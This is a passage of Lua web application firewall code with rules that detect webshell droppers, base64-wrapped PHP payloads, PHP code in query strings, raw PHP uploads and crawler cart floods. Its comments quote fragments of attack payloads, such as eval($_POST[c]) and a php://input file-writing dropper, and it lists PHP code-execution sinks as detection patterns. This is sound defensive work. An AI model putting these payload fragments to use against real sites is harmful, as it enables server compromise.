  tok = tok:match("^[^?#]*") or tok          -- a URL's query / fragment
  local base = tok:match("^.*[/\\](.*)$") or tok
  if base == ".htaccess" or base == ".user.ini" or base:find("%.inc$") then return true end
  local ext = base:match("%.[%w]+$")          -- the last one: x.php.txt is not run
  return ext ~= nil and _cve_sfl_has_exec_ext(ext)
end

function SHW.alpha(b) return b ~= nil and ((b >= 97 and b <= 122) or (b >= 65 and b <= 90)) end

-- Is the word at `at` in a command position? Returns false, or what opened
-- it: true (the start of the surface), the separator's byte (124: a pipe, for
-- tee), 40 for "$(", or the quote's byte (34 for a JSON value or sh -c "…",
-- 39 for sh -c '…'; parse ends the command at its closing quote). Reads back over blanks
-- (a JSON \t too; a JSON \n or \r is a newline), an absolute path to the verb
-- (/usr/bin/wget) and up to three prefix words (sudo, nohup, …, or an
-- assignment: HOME=/tmp wget). Every read-back is bounded, so a value of
-- repeated verbs costs linear time. A quote after anything but ':' '[' ','
-- (JSON) or -c is markup (class="cat"), not a command.
function SHW.at_command(t, at)
  local k, hops = at - 1, 0
  if t:byte(k) == 47 then                     -- /usr/bin/wget, /sbin/…
    if t:sub(k - 3, k) ~= "bin/" then return false end
    k = SHW.back(t, k, SHW.path, 32)
  end
  while true do
    if k < 1 then return true end             -- the start of the surface
    local b = t:byte(k)
    if SHW.blank[b] then
      k = SHW.back(t, k, SHW.blank, 64)
      if k > 0 and SHW.blank[t:byte(k)] then return false end
    elseif SHW.sep[b] then
      return b
    elseif (b == 110 or b == 114 or b == 116) and t:byte(k - 1) == 92 then
      if b ~= 116 then return 10 end          -- JSON \n / \r
      k = k - 2                               -- JSON \t
    elseif b == 40 then
      return t:byte(k - 1) == 36 and 40 or false  -- $( … )
    elseif b == 34 or b == 39 then
      local j = SHW.back(t, k - 1, SHW.blank, 64)
      local p = t:byte(j)
      if b == 34 and (p == 58 or p == 91 or p == 44) then return 34 end  -- "k":"…", ["…", ,"…"
      if p == 99 and t:byte(j - 1) == 45 and SHW.blank[t:byte(j - 2) or 32] then return b end  -- sh -c "…"
      return false
    elseif SHW.word[b] and hops < 3 then
      local e = k
      k = SHW.back(t, k, SHW.word, 64)
      if SHW.prefix[t:sub(k + 1, e)] then     -- sudo, nohup, … (cmd=sudo wget)
        hops = hops + 1
      elseif t:byte(k) == 61 then             -- NAME=value
        local ne = k - 1
        k = SHW.back(t, ne, SHW.name, 32)
        local p = t:byte(k)
        -- After a blank, ; | ` a newline or '=' (cmd=HOME=/tmp wget); never
        -- at the start or after '&', where name=value is a form field
        -- (comment=please echo …).
        if k == ne or k < 1 or p == 38 or not (SHW.blank[p] or SHW.sep[p]) then return false end
        hops = hops + 1
      else
        return false
      end
    else
      return false
    end
  end
end

-- The command after a verb, up to the next separator outside quotes, as shell
-- words (quotes stripped) and the targets of its > / >> redirections. It jumps
-- from one special character to the next (find), never char by char, builds
-- words from a table of pieces (never a growing string), and reads at most
-- SHW.window bytes, SHW.max_words words and SHW.max_steps special bytes (a
-- dropper command has a handful of each; a quoted payload is one word and one
-- step); the third result is the end of what it read.
--
-- It reads the raw surface, JSON included. Outside quotes: a JSON \n / \r ends
-- the command, \t is a blank, \"…\" is a quoted string, any other \x is x (\/
-- is /, as a shell escape too). A quote that has no closing one in the window,
-- or that is followed by , } ] : & or the end, closes the value the command
-- sits in (a JSON string, a form field, sh -c '…') and ends the command.
SHW.window, SHW.max_words, SHW.max_steps = 4096, 32, 256  -- a quoted webshell body fits
SHW.qend = { [44] = true, [125] = true, [93] = true, [58] = true, [38] = true }
function SHW.parse(s, from)
  local words, targets, buf = {}, {}, {}
  local n = math.min(#s, from + SHW.window)
  local want_target, i, steps = false, from, 0
  local function flush()
    if #buf > 0 then
      local w = table.concat(buf)
      buf = {}
      if want_target then targets[#targets + 1] = w; want_target = false else words[#words + 1] = w end
    end
  end
  while i <= n and #words + #targets < SHW.max_words and steps < SHW.max_steps do
    steps = steps + 1
    local j = s:find("[%s+;|&`'\">\\]", i)
    if not j or j > n then buf[#buf + 1] = s:sub(i, n); i = n + 1; break end
    if j > i then buf[#buf + 1] = s:sub(i, j - 1) end
    local c = s:byte(j)
    if c == 39 or c == 34 then                  -- ' or ": to the closing quote
      local nx = s:byte(j + 1)
      local k = s:find(c == 39 and "'" or '"', j + 1, true)
      if not k or k > n or nx == nil or SHW.qend[nx] then i = j; break end  -- the value's own end
      buf[#buf + 1] = s:sub(j + 1, k - 1); i = k + 1
    elseif c == 62 or (c == 38 and s:byte(j + 1) == 62) then  -- > >> >| &> &>>
      flush(); want_target = true
      i = (c == 38) and j + 2 or j + 1
      if s:byte(i) == 62 then i = i + 1 end
      local nx = s:byte(i)
      if nx == 124 or nx == 38 then i = i + 1 end  -- >| clobber; >&2 is an fd, read as a word
    elseif c == 10 or c == 13 or c == 59 or c == 124 or c == 38 or c == 96 then
      i = j; break                               -- \n \r ; | & `
    elseif c == 92 then                          -- a backslash
      local e = s:byte(j + 1)
      if e == 110 or e == 114 then i = j; break end  -- JSON \n \r
      if e == 116 then
        flush(); i = j + 2                       -- JSON \t
      elseif e == 34 then                        -- JSON \"…\"
        local k = s:find('\\"', j + 2, true)
        if k and k <= n then buf[#buf + 1] = s:sub(j + 2, k - 1); i = k + 2 else i = j + 2 end
      else
        if e then buf[#buf + 1] = string.char(e) end
        i = j + 2
      end
    else
      flush(); i = j + 1                         -- other whitespace, '+'
    end
  end
  flush()
  return words, targets, i
end

-- A URL that saves under its own file name (curl -O, plain wget): the path's
-- last segment, with no query (wget keeps it in the name: wp-cron.php?x).
function SHW.url_exec(w)
  local path = w:match("^%a+://[^/?#]+(/[^#]*)$")
  return path ~= nil and not path:find("?", 1, true) and SHW.is_exec(path)
end

function SHW.check(verb, words, targets)
  if verb == "touch" then
    -- An option before the first operand (touch -c -d '…' file); "--" ends them.
    for _, w in ipairs(words) do
      if w == "--" then break end
      if w:sub(1, 2) == "--" then
        if w:find("^%-%-date") or w:find("^%-%-reference") then return "TOUCH_BACKDATE" end
      elseif w:sub(1, 1) == "-" and #w > 1 then
        if w:find("[dtr]") then return "TOUCH_BACKDATE" end
      else
        break
      end
    end
    return nil
  end
  if verb == "tee" then
    for _, w in ipairs(words) do
      if w:sub(1, 1) ~= "-" and SHW.is_exec(w) then return "REDIRECT_TO_EXEC" end
    end
    return nil
  end
  if SHW.fetchers[verb] then
    -- wget with no output option saves under the URL's file name, as curl -O does.
    local remote_name, had_out = false, false
    for k, w in ipairs(words) do
      local out
      if w:find("^%-%-output%-document=") or w:find("^%-%-output=") then
        out = w:match("=(.*)$")
      elseif w == "--output" or w == "--output-document" then
        out = words[k + 1]
      elseif w == "--remote-name" then
        remote_name = true
      elseif w == "--spider" or w == "--delete-after" then
        had_out = true                                  -- keeps nothing on disk
      elseif w:find("^%-%a*o$") then
        -- -o / -O (one after lowercasing), alone or closing a cluster: a
        -- file name follows (wget -O x, curl -o x), "-" is stdout (the
        -- wget -q -O - …/wp-cron.php cron line), or curl -O names the file
        -- after the URL.
        local nxt = words[k + 1]
        had_out = true
        if nxt and nxt:sub(1, 1) ~= "-" and not nxt:find("^%a+://") then
          out = nxt
        elseif nxt ~= "-" then
          remote_name = true
        end
      elseif w:find("^%-%a*o[^%s]") and not w:find("^%-%-") then
        out = w:match("^%-%a*o(.+)$")                 -- -ox.php
      end
      if out then had_out = true end
      if out and SHW.is_exec(out) then return "FETCH_TO_EXEC" end
    end
    if verb == "wget" and not had_out then remote_name = true end
    if remote_name then
      for _, w in ipairs(words) do
        if SHW.url_exec(w) then return "FETCH_TO_EXEC" end
      end
    end
  end
  if SHW.writers[verb] then
    for _, t in ipairs(targets) do
      if SHW.is_exec(t) then return "REDIRECT_TO_EXEC" end
    end
  end
  return nil
end

-- Does an option (-x, '-x') follow the word ending at from, across blanks
-- and JSON \t? (touch -d …)
function SHW.option_next(t, p)
  local start = p
  while p - start < 64 do
    local b = t:byte(p)
    if SHW.blank[b] then p = p + 1
    elseif b == 92 and t:byte(p + 1) == 116 then p = p + 2
    else break end
  end
  if p == start then return false end
  local b = t:byte(p)
  if b == 34 or b == 39 then b = t:byte(p + 1) end
  return b == 45
end

-- One verb's occurrences in t, in order; returns the tag or nil. An
-- occurrence inside the command this verb's last parse read is an argument of
-- it, never a command, so one verb's parses never overlap (linear in the
-- surface), and it parses at most SHW.max_parses commands (each costs ~1.5 us,
-- whatever its length). Its own function so its loop gets its own JIT trace
-- (an inner loop under the verb list's loop is blacklisted and runs interpreted).
SHW.max_parses = 64
function SHW.scan(t, verb)
  local parses = 0
  local fetch, piped = SHW.fetchers[verb], verb == "tee"
  local at, next_gt, done_to = t:find(verb, 1, true), 0, 0
  while at do
    local from = at + #verb
    local nb, pb = t:byte(from) or 0, t:byte(at - 1)
    -- The word ends here (python, not pythonic) and starts a command.
    if at > done_to and not ((nb >= 48 and nb <= 57) or SHW.alpha(nb))
       and (pb == nil or SHW.lead[pb] or (pb >= 97 and pb <= 122)) then
      local cmd = SHW.at_command(t, at)
      if cmd and (not piped or cmd == 124) then          -- tee only after a pipe
        local go
        if verb == "touch" then
          go = SHW.option_next(t, from)                   -- an option must come first
        elseif fetch or piped then
          go = true
        else
          if next_gt and next_gt < from then next_gt = t:find(">", from, true) end
          go = next_gt ~= nil and next_gt <= from + SHW.window  -- a writer needs a redirect
        end
        if go then
          local words, targets, stop = SHW.parse(t, from)
          local tag = SHW.check(verb, words, targets)
          if tag then return tag end
          done_to = stop
          parses = parses + 1
          if parses >= SHW.max_parses then return nil end
        end
      end
    end
    at = t:find(verb, from, true)
  end
  return nil
end

-- s: the decoded, lowercased args+body (cfm_waf's get_norm_ab). Read in place:
-- no copy of the surface.
function _M.detect_shell_write_exec(s)
  if not s or s == "" then return nil end
  -- Every write but touch's needs an executable name somewhere (each plain
  -- find costs ~6 us on 19 KB, so a body naming none reads touch alone), and
  -- a writer's needs a redirect.
  local any_exec = has(s, ".ph") or has(s, ".inc") or has(s, ".htaccess") or has(s, ".user.ini")
  if not any_exec and not has(s, "touch") then return nil end
  local any_gt = any_exec and has(s, ">")
  for _, verb in ipairs(SHW.verbs) do
    if verb == "touch" or ((SHW.fetchers[verb] or verb == "tee") and any_exec) or any_gt then
      local tag = SHW.scan(s, verb)
      if tag then return tag end
    end
  end
  return nil
end

-- Rule 338: a payload under a SECOND base64 layer. 304 decodes one layer and
-- looks for code in it; 331 and 438 decode none. A field holding base64 of a
-- text (JSON, a command) that itself carries base64 PHP passed all three
-- (CVE-2026-154967, virgo, 2026-12-26: 35 of 35 real payloads). This runs
-- 438's opener and 331's command reader on the decoded text of each base64
-- value: a form field as PHP reads it, or a string of a JSON body.
--   NESTED_PHP_OPENER   base64 `<?php` at a value boundary in the decoded text
--   NESTED_SHELL_<tag>  331's tag on the decoded text
do
  local MIN = 40  -- shorter holds no opener with code after it

  local function look(v)
    if #v < MIN then return nil end
    v = v:gsub("[\r\n\t]+", ""):gsub(" ", "+"):gsub("%-", "+"):gsub("_", "/")
    v = v:match("^([%w+/]+)=*$")
    if not v then return nil end
    if #v % 4 == 1 then v = v:sub(1, -2) end  -- cut by the body cap
    local d = ngx.decode_base64(v .. ("="):rep(-#v % 4))
    if not d then return nil end
    if d:find("^PD9waHA") or d:find("[^%w+/_-]PD9waHA") then return "NESTED_PHP_OPENER" end
    local tag = _M.detect_shell_write_exec(lower(util.json_unescape_ascii(d)))
    return tag and ("NESTED_SHELL_" .. tag) or nil
  end

  function _M.detect_b64_nested(method, args, body, headers)
    local hit
    each_request_field(method, args, body, headers, function(_, v, _, enc)
      if hit or #v < MIN then return end
      if enc and v:find("[%%+]") then v = _form_unescape(v) end
      hit = look(v)
    end)
    if hit or method == "get" or method == "head" or not body or body == "" then return hit end
    local ct = lower(php_content_type(headers))
    if has(ct, "json") or body:find("^%s*[%[{]") then
      local text = util.json_unescape_ascii(body):gsub("\\[rnt]", "")  -- wrapped base64
      for v, at in text:gmatch('"([%w+/_%-]+=*)()') do
        -- a whole string, one the edge's cut ended, or one an escape ends
        -- (the closing quote of JSON inside a JSON string)
        local c = text:sub(at, at)
        hit = (c == '"' or c == "" or c == "\\") and look(v) or nil
        if hit then return hit end
      end
    end
    return nil
  end
end

-- Rule 339: a shell redirection in the query (`2>&1`, `2>/dev/null`). The
-- webshells of the same attack were driven by GET (`?c=id 2>&1`), and the
-- 312-317 markers know `;wget`, `;curl`, `;bash`, `;sh` only: 118 of its 299
-- commands carried one of these, and nothing else on virgo did in a day of
-- 1.74 M requests. a: the normalized query (lowercase, `+` kept).
function _M.detect_query_shell_redirect(a)
  if not a or not has(a, "2>") then return nil end
  if a:find("%f[%w]2>[%s+]*&[%s+]*1%f[%W]") then return "PAY_REDIR_STDOUT" end
  if a:find("%f[%w]2>[%s+]*/dev/null%f[%W]") then return "PAY_REDIR_NULL" end
  return nil
end


-- ─────────────────────────────────────────────────────────────────────────────
-- Rule 332 — PHP code in the query string (WAF_RCE:PHP_ARGS_<TAG>, logonly)
-- ─────────────────────────────────────────────────────────────────────────────
-- An eval-style RCE takes its PHP from a request parameter: the Fabrik
-- listfilter `<el>[value]=$h=fopen('up.php','w');fwrite($h,chr(60).…)&<el>[eval]=1`
-- that compromised dmkomotinis.gr (earth, 2026-11-12), ThinkPHP's
-- `?s=<?=file_put_contents(…,base64_decode(…))`, SPIP's `recherche=<?php …`,
-- Magento's `/paypal/transparent/response/?<?=eval(hex2bin(…))`, Drupal's
-- `name[#suffix]=eval($_POST[c])`. Rule 320 reads only shell / jndi markers and
-- the body scanners (404, 431-439) never read the query, so every one of these
-- reached the origin. A fleet read of 7 days of edge logs (8 nodes, 2026-11-13)
-- found ~150 such requests from 10+ exploit families, and no legitimate one.
--
-- The rule wants a call to a function that writes a file or runs code
-- (`name(`, not a method `->name(` / `::name(`, not part of a longer name)
-- AND something only PHP source carries. Neither alone is enough: a site
-- links `style.css?v=<?php echo rand(00000, 99999); ?>` from static HTML
-- (Googlebot fetches it, no writer in it), and a search for
-- `operating system (linux)` names a sink with no code around it. `chr(`
-- alone is not a sink (Oracle / Postgres SQLi builds strings with CHR()).
-- A name assembled from pieces (`$_f='file_put_'.'contents';$_f(…)`,
-- `('file_put_'.'contents')(…)`) is read after the `'.'` joins are dropped.
--
-- Input: the RAW query string. It is split on `&` first, as PHP splits it, so
-- an encoded `%26` (`&&` in the payload) stays in its parameter; each
-- parameter is then read with `+` as a space and url-decoded twice and
-- lowercased (normalize). Returns a tag or nil.
local PHP_ARG_SINKS = {
  "file_put_contents", "fopen", "fwrite", "fputs", "file_get_contents",
  "move_uploaded_file", "shell_exec", "passthru", "system", "exec",
  "proc_open", "popen", "pcntl_exec", "assert", "eval", "create_function",
  "call_user_func", "call_user_func_array", "include", "include_once",
  "require", "require_once", "curl_exec",
}
local PHP_ARG_DECODERS = {
  "base64_decode(", "hex2bin(", "gzinflate(", "gzuncompress(", "gzdecode(",
  "str_rot13(", "convert_uudecode(",
}
local PHP_ARG_SUPERGLOBALS = {
  "$_get", "$_post", "$_request", "$_server", "$_cookie", "$_files", "$_env", "$globals",
}

-- include / require are language constructs, mostly written without the
-- parens: `include $_GET['f'];`, `require 'http://…/x.txt';`.
local PHP_ARG_CONSTRUCTS = {
  include = true, include_once = true, require = true, require_once = true,
}

-- A call of `name` at a function-call position: not preceded by a name byte,
-- `$` (a variable), `->` / `?->` (a method) or `::` (a static method), and
-- followed by `(` after blanks or one /* */ comment, looked for in the next
-- 40 bytes only. A lone `>` before it is markup (`<php>file_put_contents(`).
-- A construct (include / require) also takes a quote or a `$` after blanks.
local function php_global_call(s, name)
  local init = 1
  while true do
    local a, b = s:find(name, init, true)
    if not a then return false end
    local prev2 = (a > 2) and s:sub(a - 2, a - 1) or ((a > 1) and s:sub(a - 1, a - 1) or "")
    local prev = prev2:sub(-1)
    if not (prev:find("^[%w_%$]$") or prev2 == "->" or prev2 == "::") then
      local after = s:sub(b + 1, b + 40)
      if after:find("^%s*%(") or after:find("^%s*/%*[^%*]*%*/%s*%(") then return true end
      if PHP_ARG_CONSTRUCTS[name] and after:find("^%s*['\"%$]") then return true end
    end
    init = b + 1
  end
end

local function php_code_context(s)
  if has(s, "<?php") or has(s, "<?=") then return "OPEN" end
  for i = 1, #PHP_ARG_SUPERGLOBALS do
    if has(s, PHP_ARG_SUPERGLOBALS[i]) then return "SUPERGLOBAL" end
  end
  for i = 1, #PHP_ARG_DECODERS do
    if has(s, PHP_ARG_DECODERS[i]) then return "DECODE" end
  end
  if s:find("[;=&%?%(%){}:]%s*return[%s%(\"'%$]") or s:find("^return[%s%(\"'%$]") then return "RETURN" end
  if s:find("%$[%a_][%w_]*%s*=[^=]") or s:find("%$[%a_][%w_]*%s*=$") then return "ASSIGN" end
  if s:find("%$[%a_][%w_]*%s*%(") then return "DYNAMIC_CALL" end
  if s:find("['\"]%s*%.%s*['\"]") then return "CONCAT" end
  if count_occurs(s, "chr(") >= 3 then return "CHR_CHAIN" end
  return nil
end

-- One parameter (name=value, or a bare key) of the decoded query.
local function php_code_param(p)
  -- The scanners' probe for PHP code evaluation in a string (`${@var_dump(
  -- md5(31337))};`): it prints a known hash when the value reaches eval or a
  -- double-quoted string. No sink call, so php_code_context never sees it.
  -- Only probes matched it on the fleet (2026-11-18, docs/waf.md "SQLi gaps").
  -- (5+ digits: the scanners' random number; `var_dump(md5(123))` in a PHP
  -- forum search is a person)
  if p:find("var_dump%s*%(%s*md5%s*%(%s*%d%d%d%d%d") then return "VAR_DUMP_MD5" end
  for i = 1, #PHP_ARG_SINKS do
    if php_global_call(p, PHP_ARG_SINKS[i]) then
      local ctx = php_code_context(p)
      if ctx then return ctx end
      break
    end
  end
  -- A sink named in a string built from pieces, then called through a
  -- variable or a parenthesised expression.
  if p:find("['\"]%s*%.%s*['\"]") then
    local j = p:gsub("['\"]%s*%.%s*['\"]", "")
    if j:find("%$[%a_][%w_]*%s*%(") or j:find("%)%s*%(") then
      for i = 1, #PHP_ARG_SINKS do
        local n = PHP_ARG_SINKS[i]
        if has(j, "'" .. n .. "'") or has(j, '"' .. n .. '"') then return "NAME_STRING" end
      end
    end
  end
  return nil
end

-- The sink and its context must sit in the same parameter: a search for
-- `system (linux)` next to an unrelated `tpl='a'.'b'` is not PHP.
function _M.detect_php_code_args(raw)
  if not raw or raw == "" then return nil end
  for rp in raw:gmatch("[^&]+") do
    -- A call needs `(`, a construct a quote or `$`: a parameter with none of
    -- them (raw or encoded) is skipped before it is decoded.
    if rp:find("[%(%%'\"%$]") then
      local p = normalize((rp:gsub("%+", " ")))
      if p:find("[%('\"%$]") then
        local tag = php_code_param(p)
        if tag then return tag end
      end
    end
  end
  return nil
end

-- ─────────────────────────────────────────────────────────────────────────────
-- Rule 416 — a PHP file posted as the raw body
-- (WAF_PHP_WEBSHELL_BODY:BODY_IS_<KIND>_<CT>, block)
-- ─────────────────────────────────────────────────────────────────────────────
-- A dropper that writes php://input to the path in its query (dmkomotinis.gr's
-- `up.php`: `fwrite(fopen($_GET['f'],'w'),file_get_contents('php://input'))`)
-- receives the webshell as the whole request body, with a Content-Type that
-- no body scanner reads: 402 reads multipart only, and 404 skips anything not
-- textual (`application/octet-stream`). The 58 KB yavuzshell.php went to six
-- paths that way, and nothing at the edge saw it.
--
-- Fires on a POST / PUT / PATCH body that opens with a PHP
-- tag (`<?php`, `<?=`; after an optional UTF-8 BOM and blanks), or with a GIF
-- header followed by one in its first 256 bytes. Whatever the Content-Type says:
-- a real form body opens with a field name, JSON with `{` / `[`, XML with
-- `<?xml` or an element, so a body that opens with a PHP tag is a PHP file
-- however it is labelled, and a dropper only has to relabel its upload to
-- pass a type-keyed exclusion (404 reads 2 KB of it; yavuzshell.php's first
-- eval is at byte 4 077). A form FIELD carrying PHP source (the cPanel File
-- Manager editor) starts with its name and is not matched.
-- A multipart Content-Type no longer excludes the body (2026-12-21): a real
-- multipart body opens with its boundary, never with a PHP tag, while PHP
-- hands the raw body to php://input whenever it does not parse multipart
-- itself, and it reads the Content-Type differently from this file. Measured
-- through the edge, Apache and PHP-FPM on virgo: `multipart/mixed` and
-- `multipart/related` (no other rule matched either), an empty Content-Type
-- line before `multipart/form-data` (PHP sees ", multipart/…") and
-- `multipart/form-data` without a boundary (402 caught those two, inside its
-- first 2 KB, max_scan_len) all left the raw body in php://input, and the old exclusion
-- skipped every one. Such
-- a hit is tagged _MULTIPART and runs at CFG.php_file_body_multipart_mode
-- (block since 2026-12-22; docs/waf.md "Rule 416").
-- The tag names the Content-Type class (NONE, OCTET, TEXT, FORM, JSON, XML,
-- MULTIPART, OTHER), which the burn-in review reads.
-- Bodies are read on the routes cfm.lua reads them (every *.php path; an
-- octet-stream body to a clean URL is not read at all).
function _M.detect_php_file_body(body, headers)
  if not body or body == "" then return nil end
  headers = headers or {}
  local head = body:sub(1, 256)
  local kind
  local h = lower(head):gsub("^\239\187\191", ""):gsub("^%s+", "")
  if h:sub(1, 5) == "<?php" or h:sub(1, 3) == "<?=" then
    kind = "PHP_FILE"
  elseif (h:sub(1, 6) == "gif87a" or h:sub(1, 6) == "gif89a") and (has(h, "<?php") or has(h, "<?=")) then
    kind = "GIF_POLYGLOT"
  else
    return nil
  end
  return kind .. "_" .. _M.php_file_body_class(headers)
end

-- Rule 416's Content-Type class (the tag's suffix): what the body claimed to
-- be. Shared with the native engine's hit, which carries only the kind
-- (cfm_waf.lua native_tag_416; cfm-edge's php_file_start check).
function _M.php_file_body_class(headers)
  headers = headers or {}
  local ct = lower(header_string(headers["content-type"] or headers["Content-Type"]))
  -- MULTIPART only when the media type itself is multipart/* (PHP decides on
  -- it, cut at the first `;`, `,` or blank): a parameter such as
  -- `application/octet-stream; x=multipart/` must not move a body to the
  -- multipart leg's own mode, which may be below the rule's (review,
  -- 2026-12-21)
  local media = ct:match("^%s*([^;,%s]*)") or ""
  if ct == "" then return "NONE"
  elseif media:sub(1, 10) == "multipart/" then return "MULTIPART"
  elseif has(ct, "application/octet-stream") then return "OCTET"
  elseif has(ct, "x-www-form-urlencoded") then return "FORM"
  elseif has(ct, "json") then return "JSON"
  elseif has(ct, "xml") then return "XML"
  elseif has(ct, "text/") then return "TEXT"
  end
  return "OTHER"
end

-- Rule 530 — WooCommerce add-to-cart by GET from a crawler (WAF_CART_CRAWL;
-- challenge_v2 since 2026-12-15 for the NO_REFERER tag only, cfm_waf.lua). WooCommerce adds a product to the cart for any request carrying
-- `add-to-cart=<id>` in $_REQUEST, and its listings print that link on every
-- product. Crawlers follow it: each request starts a session and writes a
-- cart to the shop's database, uncached, at 1-3 s of PHP each. Measured
-- 2026-11-17 on six nodes over one day: ~265 000 such GETs, ~85% from
-- self-declared crawlers (meta-externalagent alone 47 000 on mars and 65 000 on
-- titan in five hours; meta-webindexer, SERankingBacklinksBot, ClaudeBot,
-- Claude-SearchBot), the rest from rotating residential addresses with a plain
-- browser UA, one or two requests each (Imunify360's "GET add-to-cart flood
-- pattern", 7 082 addresses in two days on earth).
--
-- A shopper's GET add-to-cart is a click on the shop's own link: a same-site
-- Referer, or Sec-Fetch-Site same-origin / same-site under a no-referrer
-- policy. A shopper who already has a cart or is logged in carries the
-- WooCommerce session or login cookie. Any of those stands the rule down,
-- whatever the UA: an in-app browser can carry a crawler token (the Pinterest
-- app's UA names Pinterest), and a person's click must never be tagged a
-- crawler's. Everything else is tagged:
--   CRAWLER     — a self-declared bot UA (named crawler tokens, or a generic
--                 `...bot/`, crawl, spider, indexer or agent word);
--   NO_REFERER  — not a self-declared bot (a browser UA, an in-app browser,
--                 or no UA at all), no Referer, no Fetch Metadata naming a
--                 site (same-site or cross-site); its second return value
--                 says whether the UA is a named in-app browser;
--   XSITE       — a browser UA whose Referer is another site, or that sent
--                 no Referer but Sec-Fetch-Site cross-site (a link in an ad,
--                 a comparison site or a webmail under a no-referrer
--                 policy: possibly a person).
-- Only NO_REFERER outside an in-app browser is challenged (cfm_waf.lua's
-- clamp); the rest is measurement. Every input is client-authored and the
-- stand-downs can be forged (a crawler that sends a same-site Referer or a
-- cart cookie is not counted), so the rule never blocks or bans: acceptable
-- for what it is for (the cost of crawling), not a security boundary. Only GET / HEAD and the query string: a product page's own form
-- POSTs add-to-cart in the body.
--
-- The gate is the memoized normalize(args & body) surface the other field
-- rules share (`nab`, lowercased); past it the name is read as PHP reads it
-- (php_request_fields), case-sensitively: WooCommerce reads `add-to-cart`
-- and PHP keys are case-sensitive, so `ADD-TO-CART` adds nothing to a cart.
-- `field` is the query field read, "add-to-cart" by default. Rule 531 asks
-- for "add_to_wishlist" (the YITH WooCommerce Wishlist link: the same crawl,
-- the same stand-downs and tags; docs/waf.md "Rule 531").
-- The tables and helpers live inside the function: the main chunk is at
-- Lua's 200-local limit.
function _M.detect_wc_cart_get_crawl(method, args, headers, cookie, req_host, get_nab, field)
  field = field or "add-to-cart"
  if method ~= "get" and method ~= "head" then return nil end
  if not args or args == "" then return nil end
  headers = headers or {}
  -- get_nab is cfm_waf.check's memoized getter, called only now: a request
  -- that is no GET with a query never builds the surface for this rule.
  local nab = get_nab and get_nab() or nil
  if not field_gate_open(method, args, "", headers, nab, field) then return nil end
  -- Past the gate: only a request that names the field pays for the parse.
  local f = _M.php_request_fields(method, args, "", headers)[field]
  if not f then return nil end
  local any = false
  for i = 1, #f do
    if f[i]:find("%d") then any = true; break end
  end
  if not any then return nil end

  -- cfm_waf.check passes ctx.cookie ("" when absent); fall back to the header.
  local ck = cookie
  if ck == nil or ck == "" then ck = header_string(headers["cookie"] or headers["Cookie"]) or "" end
  ck = lower(ck)
  -- By cookie NAME (the start of the string or after a ';'), not anywhere:
  -- a value holding one of these words is no cart.
  for _, name in ipairs({ "wp_woocommerce_session_", "woocommerce_items_in_cart", "wordpress_logged_in_" }) do
    if ck:find("^%s*" .. name) or ck:find(";%s*" .. name) then return nil end
  end
  local site = lower(header_string(headers["sec-fetch-site"] or headers["Sec-Fetch-Site"]) or "")
  if site == "same-origin" or site == "same-site" then return nil end
  -- Same site for a Referer: after a leading "www." is dropped from both,
  -- the host itself or a name under it (www.shop.gr / shop.gr, m.shop.gr).
  -- Never the other way round (a bare "gr" or "com.gr" Referer would be the
  -- parent of every host under it), and not same_site's sibling rule: two
  -- tenants under one public suffix (a.com.gr, b.com.gr) are siblings.
  local ref = url_host(header_string(headers["referer"] or headers["Referer"]))
  local host = request_host(headers, req_host)
  if ref and host ~= "" then
    local r, h = ref:gsub("^www%.", ""), host:gsub("^www%.", "")
    if r == h or r:sub(-#h - 1) == "." .. h then return nil end
  end

  local ua = lower(header_string(headers["user-agent"] or headers["User-Agent"]) or "")
  -- An in-app browser is a person, though its app's name is also a crawler
  -- token: the Pinterest app appends "[Pinterest/iOS]" / "[Pinterest/Android]"
  -- (its crawler says Pinterestbot / "Pinterest/0.2"), and a link shared there
  -- opens with no Referer. ua_is_in_app_browser covers the named in-app
  -- tokens 612 already measures apart.
  local in_app = ua_is_in_app_browser(ua) or ua:find("[pinterest/", 1, true) ~= nil
  -- The generic word needs a version slash or the end after "bot"
  -- (SERankingBacklinksBot/1.0, ClaudeBot/1.0): a device name such as
  -- "CUBOT X50" is followed by a space.
  if ua ~= "" and not in_app and (ua_is_declared_crawler(ua) or ua:find("bot/") or ua:find("bot[;%)]") or ua:find("bot$")
                   or has(ua, "crawl") or has(ua, "spider") or has(ua, "indexer")
                   or has(ua, "externalagent") or has(ua, "fetcher")) then
    return "CRAWLER"
  end
  if ref or site == "cross-site" then return "XSITE" end
  -- in_app (the second value): the caller keeps a named in-app browser's
  -- NO_REFERER at logonly (a link in an app's post or ad opens with no
  -- Referer). Besides 612's list, the apps whose posts and ads open a
  -- shop's link in their own browser (530 only), read after the CRAWLER
  -- test so a crawler naming one (Snap's URL preview says "snapchat") keeps
  -- its tag and its 301. A farm can claim one: it is then only logged.
  if not in_app then
    for _, t in ipairs({ "fban/", "fbav/", "fb_iab", "instagram", "linkedinapp", "snapchat", " line/" }) do
      if ua:find(t, 1, true) then in_app = true; break end
    end
  end
  return "NO_REFERER", in_app
end


-- ── WebDAV targets (shared by rules 403 and 104) ──────────────────────────
-- A request a WebDAV client makes on behalf of the site's owner:
--   * Nextcloud / ownCloud (/remote.php/dav, /remote.php/webdav, at any
--     prefix: an install in a subdirectory). A path that only carries the
--     segment after another script (/x.php/remote.php/...) is served by that
--     script, never as a file, so the match cannot leak a file.
--   * a cPanel Web Disk host (webdisk.<domain>, Apache to cpdavd). The Host
--     is the client's, so it counts only under cfm.lua Step 0d's gates: a
--     registrable-domain name (cfm_panel_hosts.is_proxy_panel_host, asked
--     about the same name under `cpanel.`) and proxysubdomains=1 with
--     proxysubdomainsoverride=0, which route every webdisk.* Host to cpdavd.
--     Elsewhere a spoofed `Host: webdisk.x` would reach a docroot.
-- uri is the decoded path (ngx.var.uri); host the request's Host.
_M.is_webdav_target = (function()
  return function(uri, host)
    if lower(uri or ""):find("/remote%.php/") then return true end
    local h = lower(host or "")
    if not h:find("^webdisk%.") then return false end
    local okp, ph = pcall(require, "cfm_panel_hosts")
    if not (okp and type(ph) == "table" and ph.is_proxy_panel_host
            and ph.proxy_hosts_reach_panel) then
      return false
    end
    return (ph.is_proxy_panel_host("cpanel." .. h:sub(9))
            and ph.proxy_hosts_reach_panel()) and true or false
  end
end)()


-- ── Rule 104: a request for a secret file by name (WAF_SECRET_FILE) ─────────
-- A GET / HEAD / POST whose path names a file that holds secrets and that no
-- visitor asks for: an app's .env, a Git checkout or its credentials, an SSH
-- key, cloud credentials, Terraform state, a shell history, a copy of
-- wp-config.php (wp-config.*, editor leftovers included) or of another PHP
-- file (.bak / .old / .save, an editor's ~ / .swp / .swo / .orig),
-- /proc/self/environ.
--
-- The malpath list (webdetector_malpaths.txt) names the same files, but it is
-- read from the access log: the request that starts the malpath challenge has
